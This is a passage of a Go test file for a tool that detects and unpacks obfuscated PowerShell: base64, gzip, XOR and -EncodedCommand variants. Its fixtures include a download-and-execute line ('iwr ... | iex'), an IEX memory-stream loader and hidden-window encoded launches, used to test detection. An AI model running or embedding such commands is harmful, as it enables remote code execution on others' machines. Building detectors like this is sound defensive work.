	src := "$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('" + base64.StdEncoding.EncodeToString(zipped.Bytes()) + "'));IEX (New-Obj"
	if r := Run(src, Options{}); len(r.Layers) == 0 || r.Layers[0] != (Layer{"base64 (gzip)", script}) {
		t.Errorf("cut behind the literal: layers %s", layersOf(r))
	}
}

// TestBase64Broken: base64 with an end that is no cut stays as it is.
func TestBase64Broken(t *testing.T) {
	wide := utf16Base64("Write-Output 'hello there'")
	for _, src := range []string{
		"[Convert]::FromBase64String('" + wide[:33] + "')",
		"[Convert]::FromBase64String('TVqQ", "[Convert]::FromBase64String('TVo", "[Convert]::FromBase64String('/OiCAAAAYInlMcBk",
		// Bytes that are xored, with a key that is cut off.
		"$b=[Convert]::FromBase64String('amZ7AwttRlQObEFJRkBXA21GVw10RkFgT0pGTVcKDWdMVE1PTEJHcFdRSk",
		"[Convert]::FromBase64String('", "powershell -enc ", "grep -e password", "foo -enc deadbeefcafe1", "robocopy C:\\a D:\\b /e abcdefghijk",
	} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}

// TestEncodedCommandSpellings: PowerShell takes any beginning of the name, with
// a - or a /, and the base64 may be in quotes or in a variable.
func TestEncodedCommandSpellings(t *testing.T) {
	const script = "iwr http://example.com/m.ps1 | iex"
	enc := utf16Base64(script)
	for n := 1; n <= len("encodedcommand"); n++ {
		for _, dash := range []string{"-", "/", "\u2013"} {
			for _, src := range []string{"start-it powershell %s " + enc, `foo "powershell %s ` + enc + `" bar`, "$b='" + enc + "';powershell -nop %s $b"} {
				src = strings.Replace(src, "%s", dash+"EncodedCommand"[:n], 1)
				if r := Run(src, Options{}); !slices.ContainsFunc(r.Layers, func(l Layer) bool { return l == Layer{"encoded-command (utf-16le)", script} }) {
					t.Errorf("Run(%q): %s", src, layersOf(r))
				}
			}
		}
	}
	for _, src := range []string{
		"powershell -enc '" + enc + "'", `powershell -ec "` + enc + `"`, "foo 'powershell' '-enc' '" + enc + "'",
		"Start-Process powershell -ArgumentList '-nop','-enc','" + enc + "'", `saps powershell "-nop", "-encod", "` + enc + `"`,
		`{"CommandLine":"foo.exe powershell -enc \"` + enc + `\""}`,
		"$b = '" + enc + "'\nif ($x) { powershell -w hidden -enc $b }", "[string]$b=\"" + enc + "\"; & powershell /e \"$b\" -nop",
		"$b='" + enc + "'; Start-Process powershell -ArgumentList \"-nop -enc $b\"", "$b='" + enc + "'; Start-Process powershell \"-enc $b -w hidden\"; foo $x",
		"function f($c) { powershell -enc $c }; f '" + enc + "'",
	} {
		if r := Run(src, Options{}); !slices.ContainsFunc(r.Layers, func(l Layer) bool { return l == Layer{"encoded-command (utf-16le)", script} }) {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
	for _, src := range []string{
		// Other parameters, and variables that may hold something else.
		"foo -ep " + enc, "foo -encoding " + enc, "foo -encodedcommands " + enc, "foo-enc " + enc,
		"$b='" + enc + "'; $b=$b.Replace('A','B'); powershell -enc $b", "$b='" + enc + "'; $b+='QQA='; powershell -enc $b",
		"$b='" + enc + "'; Set-Variable $n 1; powershell -enc $b", "$b='" + enc + "'; powershell -ep $b", "$b='deadbeefcafe'; foo -e $b",
	} {
		if r := Run(src, Options{}); slices.ContainsFunc(r.Layers, func(l Layer) bool { return strings.HasPrefix(l.Technique, "encoded") }) {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}
